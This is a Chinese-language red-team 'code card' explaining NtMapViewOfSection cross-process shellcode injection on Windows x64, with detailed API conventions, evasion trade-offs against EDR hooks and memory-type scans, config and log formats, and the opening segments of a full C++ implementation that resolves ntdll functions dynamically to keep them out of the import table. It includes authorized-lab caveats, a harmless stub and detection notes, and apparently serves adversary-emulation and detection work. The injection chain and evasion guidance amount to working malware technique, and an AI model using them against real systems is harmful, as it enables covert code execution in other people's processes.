# NtMapViewOfSection 跨进程映射注入（R-C2X-19）
语言/运行时：C++17（MSVC x64） ｜ 平台与架构：Windows 10/11 x64 ｜ 依赖与版本：Windows SDK 10.0.22621、`kernel32.lib`、`ntdll.dll`、MSVC 19.3x（VS 2022 17.x 工具集） ｜ 前提与权限：仅已授权的隔离靶场或自有测试进程；注入端与目标均为 AMD64；可打开目标并取得 `PROCESS_CREATE_THREAD`(0x2)、`PROCESS_VM_OPERATION`(0x8)、`PROCESS_VM_READ`(0x10)、`PROCESS_VM_WRITE`(0x20)、`PROCESS_QUERY_INFORMATION`(0x400) 权限（合计 `0x43A`）；目标非 PPL/受保护进程；shellcode 仅自备无害测试桩 ｜ 动作：OpenProcess → NtCreateSection(SEC_COMMIT、PAGE_EXECUTE_READWRITE) → NtMapViewOfSection（本进程与目标进程各一份共享视图）→ 写本进程映射视图（memcpy）→ 解除本进程可写视图 → RtlCreateUserThread → 等待 → NtUnmapViewOfSection（目标侧）与关闭 Section ｜ 占位符：`<TARGET_PID>`、`<SHELLCODE_FILE>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-19 的完整可编译 C++17 单文件实现，源文件保存为 `Section映射注入.cpp`（UTF-8 无 BOM）。程序读取 `<SHELLCODE_FILE>` 指定的自备无害测试桩，创建匿名提交 Section 对象，在本进程与目标进程各映射一份共享视图，通过本进程视图写入字节，再用 `RtlCreateUserThread` 以目标侧视图地址为入口启动远程线程并等待，最后按正确顺序解除映射与关闭句柄。与 R-C2X-15 的 `VirtualAllocEx`/`WriteProcessMemory` 路径相比，本链不走跨进程写内存 API 与 `CreateRemoteThread`，内存类型从 `MEM_PRIVATE` 变为 Section 视图的 `MEM_MAPPED`。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符按 `命令行参数 > CSKF_* 环境变量 > JSON 配置文件字段 > 编译期默认宏` 合并，日志写到 `stderr`，退出码 0–4，错误短码取 D02 第 5.2 节取值。卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md) 的「代码卡」一节。`<SHELLCODE_FILE>` 长度上限沿用 D02 的 1 B–16 MiB，路径长度 ≤260 字符，配置文件 ≤1 MiB。

安全边界：

- 仅在已授权的隔离靶场、自有测试虚拟机或自有测试进程上使用；不注入系统关键进程（`lsass.exe`、`csrss.exe`、`wininit.exe`、`services.exe`、`smss.exe`、`winlogon.exe`、PID 4 的 System 等）、不注入他人设备或生产主机；不下载载荷、不关闭或规避安全软件。
- 位数一致：程序用 `IsWow64Process2` 校验注入端与目标进程的有效机器类型均为 `IMAGE_FILE_MACHINE_AMD64`（`0x8664`），否则退出 3（`E_VERIFY`），不创建 Section。
- `<SHELLCODE_FILE>` 只放自备无害测试桩，例如 3 字节 `31 C0 C3`（`xor eax,eax; ret`）或 1 字节 `C3`（`ret`），可用 PowerShell 在隔离机生成：`[IO.File]::WriteAllBytes('C:\CSKF\lab\stub.bin', [byte[]](0x31,0xC0,0xC3))`。该桩只令远程线程返回，不产生网络、文件或进程行为；本卡不含真实恶意 shellcode，不提交二进制。
- 线程入口约定：`RtlCreateUserThread` 的 `StartAddress` 为目标视图基址，`StartParameter` 同为该基址，x64 下线程入口的 `RCX` 即为目标视图基址；shellcode 应是位置无关代码，返回（`ret`）或调用 `ExitThread` 结束当前线程，不调用 `ExitProcess`；未处理异常可能终止目标进程。
- 日志不含 shellcode 字节内容、令牌或凭据；`msg` 只含 PID、模式、保护常量、NTSTATUS、字节数、视图地址与线程 ID。

## 调用链关键约定与易错点

- **`NtCreateSection` 的 `SEC_COMMIT` 与 `PAGE_EXECUTE_READWRITE` 组合**：`SEC_COMMIT`（`0x08000000`）创建匿名提交 Section，页面由页文件支撑且 `FileHandle=NULL`、`ObjectName=NULL`；`MaximumSize` 按页向上取整（x64 常见 4 KiB）。不能用 `SEC_IMAGE`（那要求 PE 映像并走加载器语义），也不宜用 `SEC_RESERVE`（未提交，访问前还需另行提交）。`PageAttributes=PAGE_EXECUTE_READWRITE`（`0x40`）决定 Section 原型页的最大权限；后续视图的 `Win32Protect` 必须与之兼容，在 `PAGE_READWRITE`（0x04）的 Section 上请求 `PAGE_EXECUTE_READ`（0x20）会失败并返回 `STATUS_INVALID_PAGE_PROTECTION`（`0xC0000045`）。因此本卡即使采用 RW→RX 模式，也把 Section 建为 `PAGE_EXECUTE_READWRITE`，再对不同视图施加各自保护。
- **两份共享视图的机制与 `InheritDisposition`**：先对 `GetCurrentProcess()` 映射一份本进程视图，再对目标进程句柄映射一份目标视图；两者指向同一 Section 对象的同一组原型页/物理页，向本进程视图 `memcpy` 即等价于写入目标视图，无需 `WriteProcessMemory`。两次调用都传 `InheritDisposition=ViewUnmap`（2）：视图不向目标的子进程继承，降低扩散面；`ViewShare`（1）会把视图传播到子进程。交接清单中的 `INHERIT_THREAD_AFFINITY` 在本链路对应 `NtMapViewOfSection` 的 `InheritDisposition`（`ViewShare`/`ViewUnmap`）语义，不是线程亲和性标志，本卡按 `ViewUnmap` 实现；这一命名对应关系在官方文档中未检索到同名常量，写卡时按参数语义解释。
- **`PAGE_EXECUTE_READWRITE` 与对齐约束**：`BaseAddress` 是输入输出参数，输入传 `nullptr` 让内核选择地址，输出取得实际视图基址；代码核对返回基址 `% 4 KiB == 0`、`ViewSize >= payload.size()`，避免按页保护粒度（4 KiB）截断或误判。若调用方显式给出基址提示，需对齐到 `GetSystemInfo().dwAllocationGranularity`（x64 通常为 64 KiB），`SectionOffset` 同样按分配粒度对齐；复用已有视图时才必须传入精确基址。本进程与目标进程的地址空间相互独立，两个视图基址通常不同，禁止把 `local_base` 直接当作线程入口传给目标进程。
- **`NtUnmapViewOfSection` 的时序与风险**：写入完成后先解除本进程 RW 视图，消除可写别名；目标侧视图**不得**在 `RtlCreateUserThread` 之前解除，也不得在线程仍运行时解除——线程 `RIP` 位于该视图内，提前解除会触发访问冲突并终止目标进程。正确顺序为：写本进程视图 → 解除本进程视图 → 创建并等待线程结束 → `NtUnmapViewOfSection(hProcess, remote_base)` 解除目标视图 → `NtClose(hSection)` → 关闭线程与进程句柄。等待超时且线程仍为 `STILL_ACTIVE` 时跳过目标视图解除并退出 2，只销毁自建测试进程或恢复快照回收，不对活跃页强行解除。
- **为什么用 `RtlCreateUserThread`**：它是 `ntdll.dll` 导出的用户态线程创建 wrapper，内部走 `NtCreateThreadEx`，不经过 `kernel32!CreateRemoteThread` 的参数检查、WOW64 分支与 loader 通知路径，用户态钩子命中面更小；传入目标视图地址即可直接以原始字节为入口。它不绕过内核进程/线程回调与 ETW-TI（`Microsoft-Windows-Threat-Intelligence`），也不产生「无痕」效果；仅凭函数返回成功不能证明 shellcode 正常执行，仍要看等待结果与线程退出码。
- **与 `VirtualAllocEx` 私有页的差异**：`VirtualAllocEx` 得到 `MEM_PRIVATE` 页，而 Section 视图在 `VirtualQueryEx` 的 `MEMORY_BASIC_INFO.Type` 中为 `MEM_MAPPED`，VAD 关联 Section 对象，匿名映射没有对应磁盘文件路径；`SEC_COMMIT` 不走映像加载器，因此不产生以 shellcode 为 `ImageLoaded` 的 Sysmon 7 事件，也不进入 PEB 模块列表。只匹配「私有 RWX 页」或「可执行页不在模块范围内」的规则会漏掉匿名可执行映射，需要补「无文件路径的 `MEM_MAPPED` 可执行视图 + Section 对象 + 跨进程句柄/线程」的关联判据。
- **「先 RW 映射写后再改 RX」的取舍**：本卡 `--mode rw-then-rx`（默认）以本进程 `PAGE_READWRITE` 视图写入、目标进程 `PAGE_EXECUTE_READ` 视图执行，写完立即解除本进程 RW 视图，使执行期只剩 RX 目标视图，少一次 `VirtualProtectEx` 调用；代价是 Section 对象的 `PageAttributes` 仍为 `PAGE_EXECUTE_READWRITE`，具备 Section 对象遥测的 EDR 仍能看到可写可执行 Section。`--mode rwx` 则让目标视图直接为 `PAGE_EXECUTE_READWRITE`，写入与执行权限合一，最易被 RWX 扫描命中。若改为「先两视图 RWX、写完再对目标视图 `VirtualProtectEx` 降到 RX」，最终 VAD 保护相同，但多一次保护变更遥测；无论哪种模式，`NtCreateSection(SEC_COMMIT, PAGE_EXECUTE_READWRITE)` 与 `NtMapViewOfSection` 的 Section 对象事件都在，不能据此声称规避了遥测。

## 配置、占位符与日志

占位符按 D02 第 2 节，只列本卡用到的项：

| 占位符 | 类型与默认值（D02） | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途 |
| --- | --- | --- | --- | --- | --- | --- |
| `<TARGET_PID>` | uint32，默认 `1234`；十进制正整数，避开 PID 4 等系统进程 | `target_pid` | `CSKF_TARGET_PID` | `CSKF_TARGET_PID_DEFAULT` | `--pid` | 目标测试进程 PID；0、4、当前进程 PID 被拒绝退出 1 |
| `<SHELLCODE_FILE>` | path，默认 `./payload/shellcode.bin`；原始字节文件 1 B–16 MiB，路径 ≤260 字符 | `shellcode_file` | `CSKF_SHELLCODE_FILE` | `CSKF_SHELLCODE_FILE_DEFAULT` | `--shellcode` | 自备无害测试桩文件；校验非空、长度与实际读取字节数 |
| `<CONFIG_FILE>` | path，默认 `./cskf.json`；入口路径 `--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB、UTF-8 无 BOM、顶层对象、禁止重复键 |
| `<LOG_LEVEL>` | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | 日志过滤级别，低于该级别不写 |

本卡自有的程序选项（非 D02 占位符，仅从命令行读取）：`--mode rwx|rw-then-rx`（默认 `rw-then-rx`）、`--wait-ms 100..600000`（默认 `5000`）、`--selftest`（只校验配置、桩文件与日志格式，不打开进程、不映射、不建线程）、`--help`（打印用法退出 0）。

隔离靶场 `cskf.json` 示例（仅本卡字段）：

```json
{
  "target_pid": 1234,
  "shellcode_file": "./payload/shellcode.bin",
  "log_level": "INFO"
}
```
条件：仅在隔离靶场临时目录使用；`target_pid` 换成自建测试进程的实际 PID，`shellcode_file` 指向自备无害测试桩；不含真实令牌、凭据与主机信息，测试后删除，不提交入库；非 ASCII 路径建议由 UTF-8 JSON 提供（避免命令行代码页问题）。
检测/噪声：读配置文件本身不产生目标侧改动；配置值不写入日志，未知字段忽略并只记一次计数告警，不打印字段值。

注入示例（只在当前测试 shell 临时设置，不写入用户级或系统级环境变量）：`CSKF_TARGET_PID=1234`、`CSKF_SHELLCODE_FILE=C:\CSKF\lab\stub.bin`、`CSKF_LOG_LEVEL=DEBUG`（PowerShell 用 `$env:CSKF_TARGET_PID='1234'`，Bash 用 `export CSKF_TARGET_PID=1234`）；编译宏示例 `cl ... /DCSKF_TARGET_PID_DEFAULT=1234 /DCSKF_SHELLCODE_FILE_DEFAULT=\"C:\\CSKF\\lab\\stub.bin\" /DCSKF_LOG_LEVEL_DEFAULT=\"INFO\" /DCSKF_CONFIG_DEFAULT=\".\\cskf.json\"`（Bash 下单引号包住含双引号的宏值）。优先级示例：`--pid 4321` 覆盖 `CSKF_TARGET_PID=1234`，后者覆盖 JSON 的 `target_pid` 与编译宏；`CSKF_TARGET_PID=abc` 退出 3（`E_VERIFY`），`--pid abc` 退出 1（`E_ARG`）。

日志字段按 D02 第 4 节：`ts`（RFC 3339 UTC 毫秒、带 `Z`）、`level`、`component`（固定 `sectioninject`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ASCII ≤256 字符），可选 `err`、`bytes`（`payload.loaded` 与 `write.ok` 记实际载荷字节数）、`duration_ms`。事件名：`config.load`、`config.loaded`、`config.unknown`、`payload.load`、`payload.loaded`、`fatal`、`selftest.begin`、`selftest.log`、`selftest.ok`、`openprocess.ok`、`openprocess.fail`、`arch.ok`、`arch.fail`、`section.created`、`section.create_fail`、`map.local_ok`、`map.local_fail`、`map.remote_ok`、`map.remote_fail`、`write.ok`、`flush.warn`、`unmap.local_ok`、`unmap.local_fail`、`thread.created`、`thread.create_fail`、`thread.wait`、`thread.exited`、`unmap.remote_ok`、`unmap.remote_fail`、`cleanup.skip`、`cleanup.section`、`cleanup.done`。

一条虚构的注入流程日志示例（时间戳、PID、地址与线程 ID 为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-22T08:00:00.123Z","level":"INFO","component":"sectioninject","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: pid=1234 mode=rw-then-rx wait_ms=5000 log_level=INFO"}
{"ts":"2026-12-22T08:00:00.140Z","level":"INFO","component":"sectioninject","event":"payload.loaded","session_id":"","task_id":"","rc":0,"msg":"shellcode loaded: 3 bytes","bytes":3}
{"ts":"2026-12-22T08:00:00.155Z","level":"INFO","component":"sectioninject","event":"section.created","session_id":"","task_id":"","rc":0,"msg":"section created: size=4096 page_prot=PAGE_EXECUTE_READWRITE (0x40) attr=SEC_COMMIT (0x08000000)"}
{"ts":"2026-12-22T08:00:00.161Z","level":"INFO","component":"sectioninject","event":"map.local_ok","session_id":"","task_id":"","rc":0,"msg":"local view mapped: base=0x1A0000 size=4096 protect=PAGE_READWRITE (0x04)"}
{"ts":"2026-12-22T08:00:00.168Z","level":"INFO","component":"sectioninject","event":"map.remote_ok","session_id":"","task_id":"","rc":0,"msg":"remote view mapped: base=0x2B0000 size=4096 protect=PAGE_EXECUTE_READ (0x20)"}
{"ts":"2026-12-22T08:00:00.170Z","level":"INFO","component":"sectioninject","event":"write.ok","session_id":"","task_id":"","rc":0,"msg":"payload copied into local section view","bytes":3}
{"ts":"2026-12-22T08:00:00.172Z","level":"INFO","component":"sectioninject","event":"unmap.local_ok","session_id":"","task_id":"","rc":0,"msg":"local writable section view unmapped before thread start"}
{"ts":"2026-12-22T08:00:00.174Z","level":"INFO","component":"sectioninject","event":"thread.created","session_id":"","task_id":"","rc":0,"msg":"remote thread created: tid=4321 start=0x2B0000 param=0x2B0000"}
{"ts":"2026-12-22T08:00:00.176Z","level":"INFO","component":"sectioninject","event":"thread.exited","session_id":"","task_id":"","rc":0,"msg":"remote thread exited: code=0x0"}
{"ts":"2026-12-22T08:00:00.178Z","level":"INFO","component":"sectioninject","event":"unmap.remote_ok","session_id":"","task_id":"","rc":0,"msg":"target section view unmapped after thread exit"}
{"ts":"2026-12-22T08:00:00.179Z","level":"INFO","component":"sectioninject","event":"cleanup.done","session_id":"","task_id":"","rc":0,"msg":"section handle and process handles closed"}
```
条件：仅在已授权隔离靶场运行；日志写到 `stderr`，需要留存时由调用方重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c .` 校验。
检测/噪声：日志是本程序自产记录，不是系统遥测；日志不含载荷字节、令牌与凭据，但含 PID、视图地址与线程 ID，属于本机操作留痕；被重定向到文件时该文件的创建/写入由调用方 shell 触发。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | 正常完成（线程已终止、目标视图已解除、Section 与句柄已关闭）；`--help`；`--selftest` 成功 |
| 1 | `E_ARG` | 未知参数、缺值、`--mode` 非 `rwx`/`rw-then-rx`、`--wait-ms` 越界或非十进制、`--pid` 非十进制或为 0/4/当前进程 PID、`--config`/`--shellcode` 为空、路径超过 260 字符、`log_level` 非枚举、显式配置文件不存在或不可读、JSON `target_pid` 为负数或超过 uint32 |
| 1 | `E_NOT_FOUND` | `<SHELLCODE_FILE>` 指向的文件不存在（`ERROR_FILE_NOT_FOUND`/`ERROR_PATH_NOT_FOUND`） |
| 2 | `E_TIMEOUT` | `WaitForSingleObject` 超时且线程仍为 `STILL_ACTIVE`：跳过目标视图解除，关闭句柄并退出 2 |
| 2 | `E_INTERNAL` | `OpenProcess` 非权限错误；`IsWow64Process2`、`NtCreateSection`、`NtMapViewOfSection`、`NtUnmapViewOfSection`、`RtlCreateUserThread`、`WaitForSingleObject`、shellcode 读取等非权限/非校验错误；意外异常 |
| 3 | `E_JSON` | JSON 配置为空、超过 1 MiB、带 UTF-8 BOM、非 UTF-8、语法错误、重复键、顶层非对象或对象结束后有多余内容 |
| 3 | `E_VERIFY` | 环境变量 `CSKF_TARGET_PID` 非十进制整数；JSON 字段类型不符；注入端或目标非 `IMAGE_FILE_MACHINE_AMD64`；shellcode 为空或超过 16 MiB；返回的视图基址未按 4 KiB 对齐或视图尺寸小于载荷；NTSTATUS 为 `STATUS_INVALID_PARAMETER`/`STATUS_INVALID_PAGE_PROTECTION` |
| 4 | `E_PERM` | `OpenProcess` 返回 `ERROR_ACCESS_DENIED`（含 PPL/受保护进程）；shellcode 或默认配置读取被拒；NTSTATUS 为 `STATUS_ACCESS_DENIED` |

## 代码单元：完整可编译源码

下面 11 个职责段拼合后是完整可编译单元，保存为 `Section映射注入.cpp`（UTF-8 无 BOM），只依赖 Windows SDK 的 `windows.h`、`kernel32.lib` 与运行时 `ntdll.dll`，不依赖任何自定义头文件或二进制；各段按源码顺序排列，块首注释标注「文件名 第 n/11 段：职责」，去掉各块首行段标注注释后顺序拼合即为 `构建：` 命令处理的文件。代码逐段注释了 ntdll 原型与动态解析、四层配置合并与 JSON 校验、Section/视图参数与 NTSTATUS 分支、以及目标与本地视图的解除顺序。

条件：仅在已授权隔离靶场、自有测试虚拟机或自有测试进程使用；运行前用 `Get-Process -Id <TARGET_PID>` 确认目标是自建测试进程，确认 `<SHELLCODE_FILE>` 是自备无害桩（如 `31 C0 C3`）；不得对系统关键进程、第三方进程、生产主机或他人设备运行，不得把真实 C2 shellcode 放入 `<SHELLCODE_FILE>`。
检测/噪声：一次运行产生 `OpenProcess`（Sysmon 10，掩码 `0x43A`）、匿名 Section 对象创建、本进程与目标进程各一次 Section 视图映射、`RtlCreateUserThread`（Sysmon 8 或等价线程创建遥测）；不经 `WriteProcessMemory`/`CreateRemoteThread`，不产生以载荷为 `ImageLoaded` 的 Sysmon 7；程序自身只读桩文件并写 `stderr` 日志。具体观测见「对应检测观测」。

构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 Section映射注入.cpp kernel32.lib`（MSVC 19.3x，VS 2022 17.x x64 开发者命令提示符；Windows SDK 10.0.22621；输出 `Section映射注入.exe`，编译产物不提交；仅静态撰写与核对，本次未编译或运行注入代码，证据状态保持 `文档核对`）。

### 1. 文件头、宏与 ntdll 动态解析

本段是整文件的入口块：编译期宏与头文件、ntdll 内部函数原型与常量（`kPageSize`、`kSecCommit`、`kSectionAccess`、`OBJECT_ATTRIBUTES` 等价布局），以及运行期从 `ntdll.dll` 动态取地址的 `resolve_nt_api` 与两个十六进制格式化工具。输入是本进程已加载的 `ntdll.dll`，输出是填充好的 `NtApi` 指针表；任一导出缺失返回 `false`，由主流程记 `fatal` 并退出 2。原型按库内 Atomic Red Team 上游声明静态整理，布局需与系统 ABI 一致；本段不打开目标进程、不创建内核对象。

```cpp
// Section映射注入.cpp 第 1/11 段：文件头、宏与 ntdll 动态解析
// 本段是整文件的第一个代码块：编译期宏、头文件包含、ntdll 内部函数原型与常量，
// 以及运行期从 ntdll.dll 动态取地址的 resolve_nt_api 与两个十六进制格式化工具。
// 各段按源码顺序拼合后即为 `构建：` 命令处理的 Section映射注入.cpp；块首段标注行是注释，不影响编译。

// Section映射注入.cpp
// R-C2X-19：NtMapViewOfSection 跨进程映射注入（C++17，Windows x64，MSVC）
// 主流程：OpenProcess(0x43A) -> IsWow64Process2 校验两端 AMD64
//   -> NtCreateSection(SEC_COMMIT, PAGE_EXECUTE_READWRITE, FileHandle=NULL)
//   -> NtMapViewOfSection(本进程, PAGE_READWRITE) 与 NtMapViewOfSection(目标进程, RWX 或 RX)
//   -> memcpy 写本进程视图（共享物理页在目标视图可见）-> NtUnmapViewOfSection(本进程 RW 视图)
//   -> RtlCreateUserThread(StartAddress=StartParameter=remote_base) -> WaitForSingleObject
//   -> 仅线程结束后 NtUnmapViewOfSection(目标视图) -> NtClose(Section) -> CloseHandle
// 配置（R-C2X-D02）：命令行 > CSKF_* 环境变量 > JSON > 编译期宏；stderr 写 JSON Lines；退出码 0–4。
// 边界：仅已授权隔离靶场或自有测试进程；<SHELLCODE_FILE> 只放自备无害桩（如 31 C0 C3：xor eax,eax; ret）；
//   不写真实 C2 地址/凭据/密钥；不提交二进制。
// 易错点：BaseAddress 为 IN OUT，输入 nullptr 让内核选址，输出按 4 KiB 页粒度核对；
//   InheritDisposition=ViewUnmap(2) 不继承给子进程；目标视图不得在线程结束前解除。

// NOMINMAX：阻止 windows.h 把 min/max 定义成宏，后面才能用 std::min 与 std::numeric_limits。
#define NOMINMAX
// WIN32_LEAN_AND_MEAN：不拉入 winsock 等少用子系统头；本卡只用到进程、内存与文件 API。
#define WIN32_LEAN_AND_MEAN
// 目标平台定为 Windows 10（0x0A00）：IsWow64Process2 与 WC_ERR_INVALID_CHARS 需此版本才在头文件中声明。
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00 // Windows 10：IsWow64Process2、WC_ERR_INVALID_CHARS
#endif
#include <windows.h>      // Win32 API：OpenProcess、CreateFileW、GetSystemInfo、WaitForSingleObject 等
#include <wow64apiset.h>  // IsWow64Process2 与 IMAGE_FILE_MACHINE_* 机器类型常量
#include <algorithm>      // std::min（分块读取长度）与 std::find（未知配置字段判定）
#include <cstdint>        // uint8_t、uint32_t、uint64_t 固定宽度整数
#include <cstdio>         // std::fputs、std::fflush、std::fprintf、std::snprintf
#include <cstdlib>        // 标准库通用声明
#include <cstring>        // std::memcpy（写共享视图）与 std::strlen（JSON 字面量比较）
#include <iomanip>        // std::setw、std::setfill、std::hex（时间戳与十六进制格式化）
#include <iterator>       // std::begin、std::end（已知字段数组遍历）
#include <limits>         // std::numeric_limits<uint32_t>::max() 十进制溢出判断
#include <map>            // std::map 承载 JSON 顶层对象键值
#include <sstream>        // std::ostringstream 拼装十六进制文本与时间戳
#include <string>         // std::string、std::wstring
#include <vector>         // std::vector<uint8_t> 承载自备测试桩字节

// ---------- 1. ntdll 类型、常量与函数原型（不依赖自定义头文件） ----------
// 下面原型与结构体按库内 Atomic Red Team 上游声明（InjectView.c、ntddk.h）静态整理，
// 布局须与系统 ABI 一致，才能在运行期用函数指针调用 ntdll 导出。

// NT_SUCCESS：NTSTATUS 最高位为 1（按 LONG 解释小于 0）表示错误，>= 0 为成功或警告。
#ifndef NT_SUCCESS
#define NT_SUCCESS(s) (((LONG)(s)) >= 0) // NTSTATUS < 0 为错误，>= 0 含成功与警告
#endif
// kPageSize：页保护粒度与视图基址对齐检查单位（4 KiB）；kSecCommit：SEC_COMMIT 属性值，创建匿名提交 Section，
// 页面由页文件支撑且无磁盘文件路径；kSectionAccess：Section 句柄所需最小权限集合（查询、读、写、执行映射）。
static constexpr ULONG kPageSize = 4096u;        // 页保护与 Section 大小粒度
static constexpr ULONG kSecCommit = 0x08000000u; // SEC_COMMIT：匿名提交页，页文件支撑
static constexpr ACCESS_MASK kSectionAccess =
    SECTION_QUERY | SECTION_MAP_READ | SECTION_MAP_WRITE | SECTION_MAP_EXECUTE; // 0x000F 最小权限

// InheritDisposition 取值：1=ViewShare（视图向目标子进程继承），2=ViewUnmap（不继承，本卡采用后者）。
enum CSKF_SECTION_INHERIT { CsKfViewShare = 1, CsKfViewUnmap = 2 }; // ViewShare 会传给子进程
// OBJECT_ATTRIBUTES 等价布局：Length 必须填自身大小；本卡 ObjectName 与 RootDirectory 留空，表示匿名 Section，
// 不产生命名对象；Attributes=0 不设 OBJ_INHERIT，避免句柄被子进程继承。
struct CSKF_OBJECT_ATTRIBUTES { // NT OBJECT_ATTRIBUTES 等价布局；ObjectName=NULL 为匿名对象
    ULONG Length; HANDLE RootDirectory; PUNICODE_STRING ObjectName;
    ULONG Attributes; PVOID SecurityDescriptor; PVOID SecurityQualityOfService;
};
// CLIENT_ID 输出结构：RtlCreateUserThread 用它回填新线程 ID（UniqueThread），日志 tid 即取该字段。
struct CSKF_CLIENT_ID { HANDLE UniqueProcess; HANDLE UniqueThread; };

// NtCreateSection 原型：SectionHandle 输出新句柄；MaximumSize 为 Section 大小（本卡传页对齐的载荷长度）；
// PageAttributes 决定原型页最大保护（本卡 PAGE_EXECUTE_READWRITE）；SectionAttributes 传 SEC_COMMIT；
// FileHandle=NULL 表示匿名提交 Section，不经磁盘文件。
typedef LONG (NTAPI *PFN_NtCreateSection)(PHANDLE SectionHandle, ACCESS_MASK DesiredAccess,
    CSKF_OBJECT_ATTRIBUTES* ObjectAttributes, PLARGE_INTEGER MaximumSize,
    ULONG PageAttributes, ULONG SectionAttributes, HANDLE FileHandle);
// NtMapViewOfSection 原型：BaseAddress 为 IN OUT（输入 nullptr 由内核选址，输出实际基址）；ViewSize 输入期望大小、
// 输出实际映射大小；InheritDisposition 取 CsKfViewUnmap；Win32Protect 为该视图的页保护。
typedef LONG (NTAPI *PFN_NtMapViewOfSection)(HANDLE SectionHandle, HANDLE ProcessHandle,
    PVOID* BaseAddress, ULONG_PTR ZeroBits, SIZE_T CommitSize, PLARGE_INTEGER SectionOffset,
    PSIZE_T ViewSize, CSKF_SECTION_INHERIT InheritDisposition, ULONG AllocationType, ULONG Win32Protect);
// NtUnmapViewOfSection 原型：ProcessHandle 决定解除哪一侧地址空间的视图，BaseAddress 为该侧视图基址。
typedef LONG (NTAPI *PFN_NtUnmapViewOfSection)(HANDLE ProcessHandle, PVOID BaseAddress);
// NtClose 原型：关闭内核对象句柄（本卡用于 Section 句柄），返回 NTSTATUS。
typedef LONG (NTAPI *PFN_NtClose)(HANDLE Handle);
// RtlCreateUserThread 原型：CreateSuspended=FALSE 立即运行；StackReserved/StackCommit 传 NULL 用默认栈；
// StartAddress 为线程入口，StartParameter 在 x64 下经 RCX 传给入口；ThreadHandle 与 ClientId 为输出。
typedef LONG (NTAPI *PFN_RtlCreateUserThread)(HANDLE ProcessHandle, PSECURITY_DESCRIPTOR SecurityDescriptor,
    BOOLEAN CreateSuspended, ULONG StackZeroBits, PULONG StackReserved, PULONG StackCommit,
    PVOID StartAddress, PVOID StartParameter, PHANDLE ThreadHandle, CSKF_CLIENT_ID* ClientId);
// NtApi：动态解析结果集合；五个指针全部非空才算解析成功，调用方据此决定是否记 fatal 并退出 2（E_INTERNAL）。
struct NtApi { PFN_NtCreateSection create_section; PFN_NtMapViewOfSection map_view;
    PFN_NtUnmapViewOfSection unmap_view; PFN_NtClose close; PFN_RtlCreateUserThread create_thread; };

// resolve_nt_api：从已加载的 ntdll.dll 动态取五个函数地址，使可执行文件导入表不出现 Nt*/RtlCreateUserThread 符号。
// 输入 a 为输出参数；返回 true 表示五个地址全部取到，false 表示 ntdll 未加载或任一导出缺失；
// 失败只读不改系统状态，调用方记 fatal 日志并退出 2，不打开进程句柄、不创建 Section。
// 动态解析避免导入表出现 Nt*/RtlCreateUserThread 符号；ntdll 在所有 Windows 进程已加载
static bool resolve_nt_api(NtApi& a) {
    // ntdll.dll 由加载器映射到每个进程，取模块基址不增加引用计数；取不到说明运行环境异常
    HMODULE m = GetModuleHandleW(L"ntdll.dll");
    if (!m) return false;
    // 按导出名取 Section 与视图相关的三个地址；GetProcAddress 失败返回 NULL，由末尾统一判空
    a.create_section = reinterpret_cast<PFN_NtCreateSection>(GetProcAddress(m, "NtCreateSection"));
    a.map_view = reinterpret_cast<PFN_NtMapViewOfSection>(GetProcAddress(m, "NtMapViewOfSection"));
    a.unmap_view = reinterpret_cast<PFN_NtUnmapViewOfSection>(GetProcAddress(m, "NtUnmapViewOfSection"));
    // 再取句柄关闭与线程创建两个地址；RtlCreateUserThread 是 ntdll 导出，不经 kernel32!CreateRemoteThread
    a.close = reinterpret_cast<PFN_NtClose>(GetProcAddress(m, "NtClose"));
    a.create_thread = reinterpret_cast<PFN_RtlCreateUserThread>(GetProcAddress(m, "RtlCreateUserThread"));
    // 五个指针全部非空才返回成功，避免后续空指针调用
    return a.create_section && a.map_view && a.unmap_view && a.close && a.create_thread;
}
// hex_u32：把 32 位无符号值格式化为带 0x 前缀的大写十六进制（如 0x8664），供日志 msg 输出。
// 输入 v 为待格式化值；返回格式化字符串；不返回错误码，唯一可能的异常来自内存分配。
static std::string hex_u32(uint32_t v) { std::ostringstream o; o << "0x" << std::hex << std::uppercase << v; return o.str(); }
// hex_ptr：把指针转成 uintptr_t 后按十六进制格式化（x64 下 64 位），用于日志里的 local_base/remote_base；
// 返回格式与 hex_u32 相同，空指针输出 0x0；同样只可能因内存分配失败抛出异常。
static std::string hex_ptr(const void* p) { std::ostringstream o; o << "0x" << std::hex << std::uppercase << reinterpret_cast<uintptr_t>(p); return o.str(); }
```
条件：见卡头前提；本段另需进程内已加载 `ntdll.dll` 并导出这五个函数（Windows 10/11 x64 默认满足）。
检测/噪声：无独立行为，随主流程（注入上下文、清理辅助与主流程前置校验）触发；`GetModuleHandleW`/`GetProcAddress` 只读本进程内存，不产生目标侧行为与系统遥测。

### 2. NTSTATUS 映射与 UTF-8/JSON 转义工具

本段是无状态文本辅助：把 `NTSTATUS` 映射为短名、D02 退出码与错误短码，供日志与返回值分类共用；并提供 UTF-8 合法性校验、宽窄字符串互转与 `msg`/`err` 的 ASCII 转义。输入为状态码或字符串，输出为字符串、整数或布尔值，均不依赖系统状态；非法输入按约定返回空串、`-1` 或 `false`。所有函数只读内存，不改变目标进程状态，也不产生日志。

```cpp
// Section映射注入.cpp 第 2/11 段：NTSTATUS 映射与 UTF-8/JSON 转义工具
// 本段是无状态辅助函数：把 NTSTATUS 映射为短名、退出码与错误短码（日志与返回值分类共用），
